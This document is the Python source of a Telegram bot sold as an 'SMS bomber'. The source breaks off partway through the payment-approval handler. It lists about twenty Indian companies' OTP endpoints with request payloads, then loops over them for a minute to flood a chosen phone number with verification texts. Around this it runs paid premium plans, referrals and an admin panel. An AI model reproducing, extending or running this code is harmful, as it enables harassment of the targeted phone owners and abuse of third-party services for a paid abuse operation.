# ═══════════════════════════════════════════════════════════════
#   DEMON SMS BOMBER — PREMIUM EDITION (RENDER READY)
#   Python 3.11 | No Pillow | Full User + Admin Panel
# ═══════════════════════════════════════════════════════════════

import telebot
import requests
import time
import json
import os
import random
import threading
from datetime import datetime, timedelta
from telebot import types
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup

# ─── CONFIG ─────────────────────────────────────────────────────
BOT_TOKEN    = os.environ.get("BOT_TOKEN", "PUT_YOUR_TOKEN_HERE")
OWNER_ID     = int(os.environ.get("OWNER_ID", "8636802864"))
BOT_USERNAME = "upna_bomberz_bot"   # without @

UPI_ID       = "molla786@freecharge"
SUPPORT_LIVE = "https://t.me/Java_code_lab_bhai_bot"
SUPPORT_TEAM = "https://t.me/ai_brain_box_2"
SUPPORT_PERS = "https://t.me/java_code_lab_2"

REQUIRED_CHANNELS = [
    {"name": "Main Channel", "url": "https://t.me/jcodeslab",       "icon": "📢", "chat_id": -1003463405816},
    {"name": "Support Chat", "url": "https://t.me/ai_brain_box_2",  "icon": "🆘", "chat_id": -1003942703166},
]

PLANS = {
    "1day": {"price": 5,  "days": 1, "label": "1 Day Premium"},
    "7day": {"price": 29, "days": 7, "label": "7 Days Premium"},
}

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

# ─── DATABASE ───────────────────────────────────────────────────
DB_DIR = "db"
os.makedirs(DB_DIR, exist_ok=True)

def load_db(name, default):
    path = f"{DB_DIR}/{name}.json"
    if not os.path.exists(path):
        with open(path, "w") as f:
            json.dump(default, f)
    try:
        with open(path, "r") as f:
            return json.load(f)
    except:
        return default

def save_db(name, data):
    try:
        with open(f"{DB_DIR}/{name}.json", "w") as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        print("save_db error:", e)

users            = load_db("users", {})
referrals        = load_db("referrals", {})
referred_by      = load_db("referred_by", {})
premium          = load_db("premium", {})
payment_requests = load_db("payment_requests", {})
bomber_history   = load_db("bomber_history", {})
banned_users     = load_db("banned", [])

# ─── SMS API LIST ──────────────────────────────────────────────
INDIA_SMS_APIS = [
    {"name": "Lenskart", "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phoneCode":"+91","telephone":"{p}"}}'},
    {"name": "NoBroker", "url": "https://www.nobroker.in/api/v3/account/otp/send",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"},
     "data": lambda p: f"phone={p}&countryCode=IN"},
    {"name": "PharmEasy", "url": "https://pharmeasy.in/api/v2/auth/send-otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Wakefit", "url": "https://api.wakefit.co/api/consumer-sms-otp/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Hungama", "url": "https://communication.api.hungama.com/v1/communication/otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobileNo":"{p}","countryCode":"+91"}}'},
    {"name": "Doubtnut", "url": "https://api.doubtnut.com/v4/student/login",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone_number":"{p}"}}'},
    {"name": "PenPencil", "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Snitch", "url": "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile_number":"+91{p}"}}'},
    {"name": "BeepKart", "url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Netmeds", "url": "https://apiv2.netmeds.com/mst/rest/v1/id/details/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Nykaa", "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"},
     "data": lambda p: f"source=sms&mobile_number={p}"},
    {"name": "Animall", "url": "https://animall.in/zap/auth/login",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Revv", "url": "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Rapido", "url": "https://customer.rapido.bike/api/otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "BetterHalf", "url": "https://api.betterhalf.ai/v2/auth/otp/send/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Mpokket", "url": "https://web-api.mpokket.in/registration/sendOtp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "ShipRocket", "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobileNumber":"{p}"}}'},
    {"name": "Smytten", "url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "CountryDelight", "url": "https://api.countrydelight.in/api/v1/customer/requestOtp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "MamaEarth", "url": "https://auth.mamaearth.in/v1/auth/initiate-signup",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
]

# ─── HELPERS ────────────────────────────────────────────────────
def is_owner(uid): return int(uid) == OWNER_ID
def is_admin(uid): return is_owner(uid)

def is_banned(uid):
    return str(uid) in banned_users and not is_admin(uid)

def is_premium(uid):
    uid = str(uid)
    if is_admin(uid): return True
    p = premium.get(uid)
    if p and p.get("expires", 0) > time.time(): return True
    return False

def premium_until(uid):
    p = premium.get(str(uid))
    if p and p.get("expires", 0) > time.time():
        return datetime.fromtimestamp(p["expires"]).strftime("%d %b %Y %H:%M")
    return "Free"

def check_join(uid):
    if is_admin(uid): return []
    nj = []
    for ch in REQUIRED_CHANNELS:
        try:
            m = bot.get_chat_member(ch["chat_id"], uid)
            if m.status not in ["member", "administrator", "creator"]:
                nj.append(ch)
        except Exception:
            nj.append(ch)
    return nj

def add_history(uid, entry):
    uid = str(uid)
    bomber_history.setdefault(uid, [])
    bomber_history[uid].append(entry)
    save_db("bomber_history", bomber_history)

def call_api(api, phone):
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 Chrome/112.0.0.0 Mobile Safari/537.36",
        "Accept": "application/json, */*",
    }
    if api.get("headers"):
        headers.update(api["headers"])
    url = api["url"](phone) if callable(api["url"]) else api["url"]
    raw = api["data"](phone) if callable(api.get("data")) else api.get("data", "")
    try:
        if api["method"] == "POST":
            r = requests.post(url, data=raw, headers=headers, timeout=6, verify=False)
        else:
            r = requests.get(url, headers=headers, timeout=6, verify=False)
        return r.status_code in [200, 201, 202]
    except Exception:
        return False

def progress_bar(pct, width=16):
    filled = int(pct * width / 100)
    return "█" * filled + "░" * (width - filled)

def format_ts(ts):
    return datetime.fromtimestamp(ts).strftime("%d %b %Y %H:%M")

# ═══════════════════════════════════════════════════════════════
#   KEYBOARDS
# ═══════════════════════════════════════════════════════════════
def main_menu(uid=None):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row("💣 New Bomber",       "📜 Bomber History")
    kb.row("🎁 Referral & Earn",  "💎 Buy Premium")
    kb.row("👤 Profile",          "📞 Support")
    if uid and is_admin(uid):
        kb.row("🛡️ Admin Panel")
    return kb

def admin_menu():
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row("👥 Users",            "📊 Dashboard")
    kb.row("📢 Send Notification","💎 Send Premium")
    kb.row("💳 Payment Requests", "💣 Bombings")
    kb.row("🏆 Referral Leaderboard", "🔙 Main Menu")
    return kb

def join_kb():
    kb = InlineKeyboardMarkup()
    for ch in REQUIRED_CHANNELS:
        kb.add(InlineKeyboardButton(f"{ch['icon']} {ch['name']}", url=ch["url"]))
    kb.add(InlineKeyboardButton("✅ Verify Join", callback_data="verify_join"))
    return kb

def plan_kb():
    kb = InlineKeyboardMarkup(row_width=1)
    kb.add(
        InlineKeyboardButton("💵 1 Day Premium — ₹5",  callback_data="buy_1day"),
        InlineKeyboardButton("💎 7 Days Premium — ₹29", callback_data="buy_7day"),
    )
    return kb

# ═══════════════════════════════════════════════════════════════
#   /start
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(commands=["start"])
def cmd_start(msg):
    uid = msg.from_user.id
    if is_banned(uid):
        bot.send_message(msg.chat.id, "🚫 You are banned.")
        return

    args = msg.text.split()
    payload = args[1] if len(args) > 1 else None

    # Result link
    if payload and payload.startswith("result_"):
        try:
            _, r_uid, ts = payload.split("_")
            hist = bomber_history.get(r_uid, [])
            found = None
            for h in hist:
                if str(int(h["started"])) == ts:
                    found = h
                    break
            if found:
                txt = (
                    f"🏆 <b>Bombing Result</b>\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"📝 {found['title']}\n"
                    f"📱 +91 {found['number']}\n"
                    f"📅 {format_ts(found['started'])}\n"
                    f"📞 Calls: {found.get('calls',0)}\n"
                    f"📨 OTPs: {found.get('otps',0)}\n"
                    f"✅ Status: {found['status']}"
                )
                bot.send_message(msg.chat.id, txt)
                return
            else:
                bot.send_message(msg.chat.id, "❌ Result not found.")
                return
        except:
            pass

    # Referral
    ref = payload if payload and not payload.startswith("result_") else None

    nj = check_join(uid)
    if nj:
        bot.send_message(msg.chat.id,
            "🔐 <b>Join All Channels First</b>\n\n"
            "📢 Main Channel\n🆘 Support Chat\n\n"
            "After joining press ✅ Verify.",
            reply_markup=join_kb())
        return

    uid_s = str(uid)
    if uid_s not in users:
        users[uid_s] = {
            "username": msg.from_user.username or "N/A",
            "first_name": msg.from_user.first_name or "User",
            "joined": time.time(),
            "total_bombs": 0,
            "total_sms": 0,
        }
        referrals.setdefault(uid_s, 0)
        save_db("users", users)
        save_db("referrals", referrals)

        if ref and ref in users and ref != uid_s and not referred_by.get(uid_s):
            referred_by[uid_s] = ref
            referrals[ref] = referrals.get(ref, 0) + 1
            save_db("referred_by", referred_by)
            save_db("referrals", referrals)
            try:
                bot.send_message(int(ref),
                    f"🎉 <b>+1 Referral!</b>\n👥 Total: <code>{referrals[ref]}</code>")
            except:
                pass

    users[uid_s]["last_seen"] = time.time()
    save_db("users", users)

    prem = "💎 Premium" if is_premium(uid) else "🆓 Free"
    bot.send_message(msg.chat.id,
        f"⚡ <b>DEMON SMS BOMBER</b> ⚡\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"👋 Welcome, <b>{msg.from_user.first_name}</b>!\n"
        f"🆔 <code>{uid}</code>\n"
        f"📦 Plan: <b>{prem}</b>\n"
        f"👥 Referrals: <code>{referrals.get(uid_s, 0)}</code>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"Select an option below 👇",
        reply_markup=main_menu(uid))

@bot.callback_query_handler(func=lambda c: c.data == "verify_join")
def cb_verify(call):
    if check_join(call.from_user.id):
        bot.answer_callback_query(call.id, "❌ Join all channels first!", show_alert=True)
    else:
        bot.answer_callback_query(call.id, "✅ Verified!")
        try:
            bot.delete_message(call.message.chat.id, call.message.message_id)
        except:
            pass
        # Fake message object to reuse cmd_start
        cmd_start(call.message)

# ═══════════════════════════════════════════════════════════════
#   NEW BOMBER FLOW
# ═══════════════════════════════════════════════════════════════
session = {}

@bot.message_handler(func=lambda m: m.text == "💣 New Bomber")
def new_bomber(msg):
    uid = msg.from_user.id
    if is_banned(uid):
        return

    prem = is_premium(uid)
    session[uid] = {}
    ask = bot.send_message(msg.chat.id,
        f"💣 <b>New Bomber — Step 1/3</b>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"📦 Plan: <b>{'Premium' if prem else 'Free'}</b>\n"
        f"⏱ Duration: <b>1 minute</b>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"📝 <b>Enter a title for this bombing:</b>\n"
        f"<i>(e.g. Testing my number)</i>",
        reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(ask, nb_title)

def nb_title(msg):
    uid = msg.from_user.id
    if uid not in session:
        return
    if not msg.text or len(msg.text) > 80:
        bot.send_message(msg.chat.id, "❌ Title required (max 80 chars).")
        return
    session[uid]["title"] = msg.text
    ask = bot.send_message(msg.chat.id,
        "💣 <b>Step 2/3</b>\n\n"
        "📱 <b>Enter target Indian number</b>\n"
        "Format: <code>9876543210</code> (10 digits, no +91)")
    bot.register_next_step_handler(ask, nb_number)

def nb_number(msg):
    uid = msg.from_user.id
    if uid not in session:
        return
    phone = ''.join(filter(str.isdigit, msg.text or ""))
    if len(phone) != 10:
        bot.send_message(msg.chat.id, "❌ Invalid! Send exactly 10 digits.")
        return
    session[uid]["number"] = phone
    prem = is_premium(uid)
    ask = bot.send_message(msg.chat.id,
        f"💣 <b>Step 3/3 — Confirm</b>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"📝 Title: <b>{session[uid]['title']}</b>\n"
        f"📱 Number: <code>+91 {phone}</code>\n"
        f"⏱ Duration: <b>1 minute</b>\n"
        f"📨 Est. calls: <b>~3</b> | OTPs: <b>~29</b>\n"
        f"💎 Plan: <b>{'Premium' if prem else 'Free'}</b>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"✅ Type <code>CONFIRM</code> to start\n"
        f"❌ Type <code>CANCEL</code> to abort")
    bot.register_next_step_handler(ask, nb_confirm)

def nb_confirm(msg):
    uid = msg.from_user.id
    if uid not in session:
        return
    if not msg.text or msg.text.upper() != "CONFIRM":
        session.pop(uid, None)
        bot.send_message(msg.chat.id, "❌ Cancelled.", reply_markup=main_menu(uid))
        return

    data = session.pop(uid)
    title, phone = data["title"], data["number"]

    entry = {
        "title": title,
        "number": phone,
        "started": time.time(),
        "status": "running",
        "calls": 0,
        "otps": 0,
        "duration_min": 1,
    }
    add_history(uid, entry)

    msg_status = bot.send_message(msg.chat.id,
        f"💥 <b>Bombing started!</b>\n🎯 <code>+91 {phone}</code>\n⏱ 1 minute",
        reply_markup=main_menu(uid))

    threading.Thread(target=run_bombing,
                     args=(uid, msg.chat.id, msg_status.message_id, entry),
                     daemon=True).start()

def run_bombing(uid, chat_id, msg_id, entry):
    phone = entry["number"]
    end = time.time() + 60
    calls = 0
    otps = 0
    last_edit = 0

    while time.time() < end:
        for api in INDIA_SMS_APIS:
            if time.time() >= end:
                break
            calls += 1
            if call_api(api, phone):
                otps += 1

            if time.time() - last_edit >= 4:
                last_edit = time.time()
                rem = int(end - time.time())
                pct = int((60 - rem) / 60 * 100)
                bar = progress_bar(pct)
                try:
                    bot.edit_message_text(
                        chat_id=chat_id, message_id=msg_id, parse_mode="HTML",
                        text=(f"💥 <b>Bombing...</b>\n"
                              f"━━━━━━━━━━━━━━━━━\n"
                              f"🎯 <code>+91 {phone}</code>\n"
                              f"⏱ Remaining: <b>{rem}s</b>\n"
                              f"[<code>{bar}</code>] {pct}%\n"
                              f"━━━━━━━━━━━━━━━━━\n"
                              f"📞 Calls: <code>{calls}</code>\n"
                              f"📨 OTPs: <code>{otps}</code>"),
                        reply_markup=None)
                except:
                    pass

    uid_s = str(uid)
    entry["status"] = "done"
    entry["calls"] = calls
    entry["otps"] = otps
    entry["finished"] = time.time()
    bomber_history[uid_s][-1] = entry
    save_db("bomber_history", bomber_history)

    users[uid_s]["total_bombs"] = users[uid_s].get("total_bombs", 0) + 1
    users[uid_s]["total_sms"] = users[uid_s].get("total_sms", 0) + otps
    save_db("users", users)

    link = f"https://t.me/{BOT_USERNAME}?start=result_{uid_s}_{int(entry['started'])}"

    try:
        bot.edit_message_text(
            chat_id=chat_id, message_id=msg_id, parse_mode="HTML",
            text=(f"🏆 <b>Bombing Complete!</b>\n"
                  f"━━━━━━━━━━━━━━━━━\n"
                  f"🎯 <code>+91 {phone}</code>\n"
                  f"━━━━━━━━━━━━━━━━━\n"
                  f"📞 Calls: <code>{calls}</code>\n"
                  f"📨 OTPs Sent: <code>{otps}</code>\n"
                  f"⏱ Duration: <b>60s</b>\n"
                  f"━━━━━━━━━━━━━━━━━\n"
                  f"🔗 <b>Result link:</b>\n{link}"),
            reply_markup=main_menu(uid))
    except:
        pass

# ═══════════════════════════════════════════════════════════════
#   BOMBER HISTORY
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "📜 Bomber History")
def history(msg):
    uid = str(msg.from_user.id)
    hist = bomber_history.get(uid, [])
    if not hist:
        bot.send_message(msg.chat.id, "📭 No bombing history yet.",
                         reply_markup=main_menu(msg.from_user.id))
        return
    kb = InlineKeyboardMarkup(row_width=1)
    for i, h in enumerate(reversed(hist[-10:])):
        idx = len(hist) - 1 - i
        kb.add(InlineKeyboardButton(
            f"📝 {h['title']} — +91{h['number']} ({h['status']})",
            callback_data=f"hist_{idx}"))
    bot.send_message(msg.chat.id,
        f"📜 <b>Your Bomber History</b> ({len(hist)} total)\n👇 Tap to view details",
        reply_markup=kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith("hist_"))
def hist_detail(call):
    uid = str(call.from_user.id)
    idx = int(call.data.split("_")[1])
    hist = bomber_history.get(uid, [])
    if idx < 0 or idx >= len(hist):
        bot.answer_callback_query(call.id, "Not found")
        return
    h = hist[idx]
    dt = format_ts(h["started"])
    txt = (f"📝 <b>{h['title']}</b>\n"
           f"━━━━━━━━━━━━━━━━━\n"
           f"📱 Target: <code>+91 {h['number']}</code>\n"
           f"📅 Date: {dt}\n"
           f"⏱ Duration: {h.get('duration_min',1)} min\n"
           f"📞 Calls: <code>{h.get('calls',0)}</code>\n"
           f"📨 OTPs: <code>{h.get('otps',0)}</code>\n"
           f"✅ Status: <b>{h['status']}</b>")
    bot.edit_message_text(txt, call.message.chat.id, call.message.message_id)

# ═══════════════════════════════════════════════════════════════
#   REFERRAL
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "🎁 Referral & Earn")
def referral(msg):
    uid = str(msg.from_user.id)
    cnt = referrals.get(uid, 0)
    link = f"https://t.me/{BOT_USERNAME}?start={uid}"
    can_claim = cnt >= 8
    claimed = premium.get(uid, {}).get("from_ref", False)

    kb = InlineKeyboardMarkup()
    if can_claim and not claimed:
        kb.add(InlineKeyboardButton("🎁 Claim 3-Day Premium", callback_data="claim_ref_premium"))
    elif claimed:
        kb.add(InlineKeyboardButton("✅ Premium Claimed", callback_data="noop"))

    bot.send_message(msg.chat.id,
        f"🎁 <b>Referral & Earn</b>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"👥 Your Referrals: <b>{cnt}</b>\n"
        f"🎯 Target: <b>8 referrals → 3-day Premium</b>\n"
        f"[<code>{progress_bar(min(cnt,8)/8*100)}</code>] {min(cnt,8)}/8\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"🔗 <b>Your Referral Link:</b>\n<code>{link}</code>\n\n"
        f"{'🎉 You can claim your 3-day Premium!' if can_claim and not claimed else '🔒 Need ' + str(max(0,8-cnt)) + ' more referrals'}",
        reply_markup=kb, disable_web_page_preview=True)

@bot.callback_query_handler(func=lambda c: c.data == "claim_ref_premium")
def cb_claim_ref(call):
    uid = str(call.from_user.id)
    if referrals.get(uid, 0) < 8:
        bot.answer_callback_query(call.id, "Need 8 referrals!", show_alert=True)
        return
    if premium.get(uid, {}).get("from_ref"):
        bot.answer_callback_query(call.id, "Already claimed!")
        return
    expires = time.time() + 3 * 86400
    premium[uid] = {"plan": "ref_3day", "expires": expires, "from_ref": True}
    save_db("premium", premium)
    bot.answer_callback_query(call.id, "🎉 Claimed! 3-day Premium activated!")
    bot.send_message(call.message.chat.id,
        f"🎉 <b>3-Day Premium Activated!</b>\nExpires: {premium_until(uid)}")

@bot.callback_query_handler(func=lambda c: c.data == "noop")
def cb_noop(call):
    bot.answer_callback_query(call.id, "Already claimed")

# ═══════════════════════════════════════════════════════════════
#   BUY PREMIUM
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "💎 Buy Premium")
def buy_premium(msg):
    uid = str(msg.from_user.id)
    if is_premium(uid):
        bot.send_message(msg.chat.id,
            f"💎 <b>You already have Premium!</b>\n"
            f"Expires: <b>{premium_until(uid)}</b>\n\n"
            f"⚠️ You cannot buy another plan while premium is active.",
            reply_markup=main_menu(msg.from_user.id))
        return
    bot.send_message(msg.chat.id,
        f"💎 <b>Premium Plans</b>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"Choose a plan below 👇",
        reply_markup=plan_kb())

@bot.callback_query_handler(func=lambda c: c.data.startswith("buy_"))
def cb_buy(call):
    plan_key = call.data.replace("buy_", "")
    plan = PLANS.get(plan_key)
    if not plan:
        return
    if is_premium(call.from_user.id):
        bot.answer_callback_query(call.id, "You already have premium!", show_alert=True)
        return

    txt = (f"💳 <b>Payment — {plan['label']}</b>\n"
           f"━━━━━━━━━━━━━━━━━\n"
           f"💰 Amount: <b>₹{plan['price']}</b>\n"
           f"⏱ Duration: <b>{plan['days']} day(s)</b>\n"
           f"━━━━━━━━━━━━━━━━━\n"
           f"📲 <b>UPI ID:</b>\n<code>{UPI_ID}</code>\n\n"
           f"1️⃣ Pay ₹{plan['price']} to the UPI ID above\n"
           f"2️⃣ Take a screenshot of payment\n"
           f"3️⃣ Upload the screenshot here 👇\n\n"
           f"<i>Tap below to send screenshot</i>")
    bot.edit_message_text(txt, call.message.chat.id, call.message.message_id,
        reply_markup=InlineKeyboardMarkup().add(
            InlineKeyboardButton("📤 Upload Payment Screenshot", callback_data=f"upload_{plan_key}")))
    session[call.from_user.id] = {"plan": plan_key}

@bot.callback_query_handler(func=lambda c: c.data.startswith("upload_"))
def cb_upload(call):
    plan_key = call.data.replace("upload_", "")
    session[call.from_user.id] = {"plan": plan_key}
    bot.send_message(call.message.chat.id,
        "📤 <b>Send payment screenshot now</b>\n<i>(as photo)</i>")
    bot.register_next_step_handler_by_chat_id(call.message.chat.id, receive_payment_screenshot)

def receive_payment_screenshot(msg):
    uid = msg.from_user.id
    if uid not in session or "plan" not in session[uid]:
        bot.send_message(msg.chat.id, "❌ Session expired.")
        return
    if not msg.photo:
        bot.send_message(msg.chat.id, "❌ Please send a photo.")
        return

    plan_key = session[uid]["plan"]
    plan = PLANS[plan_key]
    req_id = f"REQ{int(time.time())}{uid}"
    file_id = msg.photo[-1].file_id

    payment_requests[req_id] = {
        "user_id": str(uid),
        "username": msg.from_user.username or "N/A",
        "plan": plan_key,
        "plan_label": plan["label"],
        "amount": plan["price"],
        "photo": file_id,
        "created": time.time(),
        "status": "pending",
    }
    save_db("payment_requests", payment_requests)
    session.pop(uid, None)

    bot.send_message(msg.chat.id,
        f"✅ <b>Payment Submitted!</b>\n"
        f"🆔 Request: <code>{req_id}</code>\n"
        f"💎 Plan: {plan['label']}\n"
        f"⏳ <b>Awaiting admin approval...</b>\n"
        f"You'll be notified once approved.",
        reply_markup=main_menu(uid))

    try:
        kb = InlineKeyboardMarkup(row_width=2)
        kb.add(InlineKeyboardButton("✅ Approve", callback_data=f"pay_ok_{req_id}"),
               InlineKeyboardButton("❌ Reject", callback_data=f"pay_no_{req_id}"))
        bot.send_photo(OWNER_ID, file_id,
            caption=(f"💳 <b>New Payment Request</b>\n"
                     f"━━━━━━━━━━━━━━━━━\n"
                     f"🆔 <code>{req_id}</code>\n"
                     f"👤 @{msg.from_user.username or 'N/A'} (<code>{uid}</code>)\n"
                     f"💎 Plan: {plan['label']}\n"
                     f"💰 ₹{plan['price']}"),
            reply_markup=kb)
    except Exception as e:
        print("Admin notify failed:", e)

# ═══════════════════════════════════════════════════════════════
#   PROFILE & SUPPORT
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "👤 Profile")
def profile(msg):
    uid = str(msg.from_user.id)
    ud = users.get(uid, {})
    jd = format_ts(ud.get("joined", time.time()))
    plan = "💎 Premium" if is_premium(uid) else "🆓 Free"
    exp = premium_until(uid)

    bot.send_message(msg.chat.id,
        f"👤 <b>Your Profile</b>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"🆔 ID: <code>{uid}</code>\n"
        f"👤 Name: {ud.get('first_name','N/A')}\n"
        f"📅 Joined: {jd}\n"
        f"👥 Referrals: <code>{referrals.get(uid,0)}</code>\n"
        f"💣 Total Bombs: <code>{ud.get('total_bombs',0)}</code>\n"
        f"📨 Total OTPs: <code>{ud.get('total_sms',0)}</code>\n"
        f"💎 Plan: <b>{plan}</b>\n"
        f"⏳ Expires: {exp}",
        reply_markup=main_menu(msg.from_user.id))

@bot.message_handler(func=lambda m: m.text == "📞 Support")
def support(msg):
    kb = InlineKeyboardMarkup(row_width=1)
    kb.add(
        InlineKeyboardButton("💬 Live Chat",     url=SUPPORT_LIVE),
        InlineKeyboardButton("👥 Team Chat",     url=SUPPORT_TEAM),
        InlineKeyboardButton("📩 Personal Chat", url=SUPPORT_PERS),
    )
    bot.send_message(msg.chat.id, "📞 <b>Support</b>\nChoose a contact:", reply_markup=kb)

# ═══════════════════════════════════════════════════════════════
#   ADMIN PANEL
# ═══════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text == "🛡️ Admin Panel" and is_admin(m.from_user.id))
def admin_panel(msg):
    bot.send_message(msg.chat.id, "🛡️ <b>Admin Panel</b>", reply_markup=admin_menu())

@bot.message_handler(func=lambda m: m.text == "👥 Users" and is_admin(m.from_user.id))
def admin_users(msg):
    total = len(users)
    prem = sum(1 for u in users if is_premium(u))
    bot.send_message(msg.chat.id,
        f"👥 <b>Users</b>\nTotal: {total}\nPremium: {prem}\nFree: {total - prem}")

@bot.message_handler(func=lambda m: m.text == "📊 Dashboard" and is_admin(m.from_user.id))
def admin_dash(msg):
    tb = sum(u.get("total_bombs",0) for u in users.values())
    ts = sum(u.get("total_sms",0) for u in users.values())
    pending = sum(1 for r in payment_requests.values() if r["status"] == "pending")
    bot.send_message(msg.chat.id,
        f"📊 <b>Dashboard</b>\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"👥 Users: <code>{len(users)}</code>\n"
        f"💎 Premium: <code>{sum(1 for u in users if is_premium(u))}</code>\n"
        f"💣 Attacks: <code>{tb}</code>\n"
        f"📨 OTPs: <code>{ts}</code>\n"
        f"💳 Pending Pay: <code>{pending}</code>")

@bot.message_handler(func=lambda m: m.text == "📢 Send Notification" and is_admin(m.from_user.id))
def admin_notif(msg):
    ask = bot.send_message(msg.chat.id, "📢 Send message to broadcast:")
    bot.register_next_step_handler(ask, do_broadcast)

def do_broadcast(msg):
    if not msg.text:
        return
    sent = fail = 0
    for uid in users:
        try:
            bot.send_message(int(uid), f"📢 <b>Notification</b>\n\n{msg.text}")
            sent += 1
        except:
            fail += 1
    bot.send_message(msg.chat.id, f"✅ Sent: {sent}, ❌ Failed: {fail}")

@bot.message_handler(func=lambda m: m.text == "💎 Send Premium" and is_admin(m.from_user.id))
def admin_send_premium(msg):
    ask = bot.send_message(msg.chat.id, "Format: <code>USER_ID days</code>\nExample: <code>123456 7</code>")
    bot.register_next_step_handler(ask, do_send_premium)

def do_send_premium(msg):
    try:
        uid, days = msg.text.split()
        days = int(days)
        expires = time.time() + days * 86400
        premium[str(uid)] = {"plan": f"admin_{days}day", "expires": expires}
        save_db("premium", premium)
        bot.send_message(msg.chat.id, f"✅ Premium {days}d → {uid}")
        try:
            bot.send_message(int(uid), f"🎁 <b>Premium Activated!</b>\nExpires in {days} days")
        except:
            pass
    except:
        bot.send_message(msg.chat.id, "❌ Format: USER_ID days")

@bot.message_handler(func=lambda m: m.text == "💳 Payment Requests" and is_admin(m.from_user.id))
def admin_payments(msg):
    pending = {k: v for k, v in payment_requests.items() if v["status"] == "pending"}
    if not pending:
        bot.send_message(msg.chat.id, "📭 No pending payment requests.")
        return
    for rid, r in pending.items():
        kb = InlineKeyboardMarkup(row_width=2)
        kb.add(InlineKeyboardButton("✅ Approve", callback_data=f"pay_ok_{rid}"),
               InlineKeyboardButton("❌ Reject", callback_data=f"pay_no_{rid}"))
        try:
            bot.send_photo(msg.chat.id, r["photo"],
                caption=(f"🆔 <code>{rid}</code>\n👤 @{r['username']} ({r['user_id']})\n"
                         f"💎 {r['plan_label']}\n💰 ₹{r['amount']}"),
                reply_markup=kb)
        except Exception as e:
            print("send_photo error:", e)

@bot.callback_query_handler(func=lambda c: c.data.startswith("pay_ok_") or c.data.startswith("pay_no_"))
def cb_pay(call):
    if not is_admin(call.from_user.id):
        bot.answer_callback_query(call.id, "Admin only", show_alert=True)
        return
    parts = call.data.split("_", 2)
    action, req_id = parts[1], parts[2]
    req = payment_requests.get(req_id)
    if not req:
        return
    if action == "ok":
        plan = PLANS[req["plan"]]
        expires = time.time() + plan["days"] * 86400
        premium[req["user_id"]] = {"plan": req["plan"], "expires": expires}
        save_db("premium", premium)
        req["status"] = "approved"
        save_db("payment_requests", payment_requests)
        try:
            bot.send_message(int(req["user_id"]),
                f"✅ <b>Payment Approved!</b>\n💎 Plan: {plan['label']}\n⏳ Activated!")
        except:
